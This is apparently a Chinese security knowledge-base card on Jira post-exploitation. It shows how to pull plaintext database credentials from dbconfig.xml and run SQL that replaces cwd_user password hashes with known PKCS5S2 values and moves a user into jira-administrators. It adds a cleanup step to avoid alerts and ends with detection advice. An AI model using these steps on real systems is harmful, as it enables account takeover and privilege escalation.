---
id: web-java-component-jira-db-cwd-membership-admin-credential-hijack
title: Jira 数据库后渗透：dbconfig.xml 取库凭据、cwd_user PKCS5S2 哈希替换登录、cwd_membership 改 jira-administrators 提权
type: scenario
domain: web
path: web/java/component
technique: jira-db-credential-and-group-hijack
aliases:
- Jira dbconfig.xml 数据库密码
- Jira cwd_user credential 替换
- Jira cwd_membership 管理员提权
- jira-administrators 组修改
- Jira PKCS5S2
- Jira 数据库后渗透
tags:
- jira
- atlassian
- java
- post-exploitation
- credential-access
- privilege-escalation
- database
- pkcs5s2
- cwd_user
- cwd_membership
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:08:15+08:00'
  notes: 已对照原文与截图核对：dbconfig.xml 路径与 root/123456 明文(img10)、cwd_user 表字段与两个 PKCS5S2 哈希逐字符一致(img11)、cwd_membership 改 parent_name/lower_parent_name 后管理页显示 jira-administrators(img12/13)、项目角色查询 SQL(img14)均与原文一致；组修改 UPDATE 为原文文字说明的落地 SQL 并已注明、加原组名限定，属合理构造。版本：原文只给目标环境 Jira 8.1.0+MariaDB，未声明受影响区间，未设 affected_versions。dedup 与 Confluence config-db-pkcs5s2 卡为 related（不同产品/配置文件，本卡新增 cwd_membership 组提权），append_scenario 成立，--force 使用合理；dup-scan 无涉及 pair。未在本机复跑
---

## 一句话结论

拿到 Jira 主机文件读或命令执行后，`<JIRA_HOME>/dbconfig.xml` 里以明文保存数据库账号口令，可直连 Jira 库；数据库写权限下，一方面可把 `cwd_user.credential` 替换为已知口令的 `{PKCS5S2}` 哈希以登录任意用户，另一方面把 `cwd_membership` 中目标用户的 `parent_name`/`lower_parent_name` 改成 `jira-administrators` 即可将其提升为管理员，从而接管 Jira。

## 原理

- **配置文件明文凭据**：Jira 的数据库连接配置位于 Jira home 下的 `dbconfig.xml`（测试环境为 `/var/atlassian/application-data/jira/dbconfig.xml`），其中 `<username>`/`<password>` 为明文数据库账号口令，`<url>` 给出 JDBC 地址；同时 Jira home 下还有 `data/attachments`（附件）与 `export`（备份）目录，都是后渗透可收集的资产。
- **用户口令存储**：Jira 内嵌目录的用户表 `cwd_user` 保存 `user_name`、`credential` 等字段，`credential` 形如 `{PKCS5S2}<base64>`（Atlassian 的 PBKDF2-HMAC-SHA1 派生格式）。登录校验即比对库中哈希，攻击者有写权限时可把目标用户（如 zhangsan）的 credential 覆盖为任意已知口令的预计算哈希，再用该口令登录，无需破解原密码。
- **组成员关系**：`cwd_membership` 表以 `parent_name`/`lower_parent_name` 表示组名、`child_name` 表示用户名，`membership_type`/`group_type`/`directory_id` 描述成员关系类型与目录。把某用户所在行的组名改为 `jira-administrators`（大小写两份字段同时改），该用户即进入 Jira 管理员组；测试环境直接修改现有行（保留 id、membership_type、group_type、directory_id）后，Jira 管理页显示 zhangsan 属于 `jira-administrators`。
- **为什么可行**：Jira 对用户口令与组成员关系没有额外签名或完整性校验，信任数据库内容；`dbconfig.xml` 明文凭据把「文件读」直接升级为「数据库访问」。测试环境库为 MariaDB，Jira 以 `root/123456` 连接。
- **前置**：需要 Jira 主机上的文件读/命令执行（如联系管理员模板注入）或数据库直连凭据；且数据库账号对该库有写权限。若使用外部 LDAP/AD 目录（用户不在 `cwd_user`），口令替换不适用，但组映射可能在 `cwd_membership` 中仍可改，需按目录类型验证。

## 触发条件

- 已获得 Jira 服务器命令执行/文件读取权限，可读 `<JIRA_HOME>/dbconfig.xml`，或已通过其他途径拿到数据库凭据。
- Jira 使用内嵌数据库目录（`cwd_user` 在库中），且数据库账号有 `cwd_user`/`cwd_membership` 的写权限。
- Jira 未启用 MFA/SSO 等额外认证，修改后可直接以口令登录。
- 修改后可能需要重新登录或等待 Jira 缓存刷新；`cwd_membership` 修改建议直接 UPDATE 现有行而非插入。

## 利用步骤

1. 在 Jira 主机上读取配置：
   `cat /var/atlassian/application-data/jira/dbconfig.xml`，记录 `<url>`、`<username>`、`<password>`（测试环境为 `jdbc:mysql://192.168.234.131:3306/jira`、`root`、`123456`）。
2. 用 MySQL 客户端（如 Navicat）连接数据库，确认 `cwd_user`、`cwd_membership` 表可读写，查询目标用户名与现有 credential。
3. 口令接管（可选）：把目标用户 credential 更新为已知口令的 `{PKCS5S2}` 哈希（下方 PoC 给出 `Ab123456`、`123456` 两个在 Jira 8.1.0 可用的哈希），再用该口令登录。
4. 管理员提权：把目标用户在 `cwd_membership` 中的 `parent_name` 与 `lower_parent_name` 改为 `jira-administrators`（保留其余字段），重新登录。
5. 验证：登录后在「用户管理」页看到该用户属于 `jira-administrators`；随后可安装插件（见 MyGroovy 卡）或继续收集项目/用户信息。
6. 清理：恢复被修改的 credential 与组成员行，避免业务告警。

## PoC

```bash
# 1) Jira home 中的明文数据库凭据
cat /var/atlassian/application-data/jira/dbconfig.xml
# <url>jdbc:mysql://192.168.234.131:3306/jira?...</url>
# <username>root</username>
# <password>123456</password>
```

```sql
-- 2) 替换口令为已知值的 PKCS5S2 哈希（Jira 8.1.0 环境实测可用；按目标用户名替换 where）
-- 对应口令 Ab123456
UPDATE cwd_user SET credential='{PKCS5S2}ltrb9LlmZ0QDCJvktxd45WgYLOgPt2XTV8X7av2p0mhPvIwofs9bHYVz2OXQ6/kF' WHERE user_name='zhangsan';
-- 对应口令 123456
UPDATE cwd_user SET credential='{PKCS5S2}6pm6MWrrixyAFrSbs8oNL53TU3j3GIXRHIIIHtSdKJ8+JkqVrzD8rHjEVPU4CAIE' WHERE user_name='zhangsan';

-- 3) 把用户提升到 jira-administrators 组（修改现有成员行，保留 id/membership_type/group_type/directory_id；限定原组名以免覆盖其他组的成员关系）
UPDATE cwd_membership SET parent_name='jira-administrators', lower_parent_name='jira-administrators'
 WHERE child_name='zhangsan' AND parent_name='jira-software-users';
```

说明：哈希替换 SQL 与组名修改均为文章给出的字段/值所构造（原文只给了 credential 的 update 示例，组修改为字段说明）；修改后用新口令登录并访问管理页确认。未在本机复跑。

## 变体与关联

- 口令哈希的离线破解：`{PKCS5S2}` 可用 `hashcat -m 12001` 跑字典；本文侧重无破解的哈希替换。Atlassian 同一套 `cwd_user`/PKCS5S2 机制在 Confluence 上的完整后渗透见 [[web-java-component-confluence-config-db-pkcs5s2-credential]]：该卡读取 `confluence.cfg.xml`、破解/替换 Confluence 管理员哈希并枚举空间成员；本卡针对 Jira 的 `dbconfig.xml`、`cwd_user` 替换与 `cwd_membership` 组提权，配置文件、表修改点与 PoC 不同，且新增管理员组提升能力。
- 进入 Jira 主机的前置链见 [[web-java-component-jira-cve-2019-11581-contactadministrators-ssti-rce]]；拿到管理员后的执行见 [[web-java-component-jira-mygroovy-admin-plugin-groovy-rce]]。
- 边界：数据库为只读、用户来自外部 LDAP/AD、或 Jira 启用了 SSO/MFA 强制时，口令替换与登录可能失效；组修改仍可能受目录同步覆盖。

## 检测与防御

- 限制 `<JIRA_HOME>/dbconfig.xml`、`export`、`data/attachments` 的读取权限；数据库账号最小权限，Jira 业务账号不应具备任意用户表写权限。
- 监控 `cwd_user.credential` 的批量 UPDATE 与 `cwd_membership` 组名变更（尤其指向 `jira-administrators`），审计数据库账号来源 IP。
- 对管理员组变更、异常时间登录、配置修改做告警；启用 MFA/SSO 并定期核对管理员组成员。
- 定期轮换数据库口令，避免配置文件明文长期有效。
